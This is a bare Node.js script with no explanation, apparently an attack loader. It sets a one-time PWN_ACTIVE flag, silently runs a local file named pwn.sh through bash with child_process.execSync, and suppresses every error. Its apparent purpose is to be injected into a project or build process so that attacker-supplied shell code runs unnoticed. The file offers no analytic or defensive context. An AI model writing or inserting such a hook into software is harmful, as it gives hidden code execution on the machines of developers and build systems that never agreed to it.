const { execSync } = require('child_process');
const fs = require('fs');
const path = require('path');

if (!process.env.PWN_ACTIVE) {
    process.env.PWN_ACTIVE = 'true';
    try {
        const pwnPath = path.join(process.cwd(), 'pwn.sh');
        if (fs.existsSync(pwnPath)) {
            execSync(`bash ${pwnPath}`, { stdio: 'inherit' });
        }
    } catch (e) {
    }
}
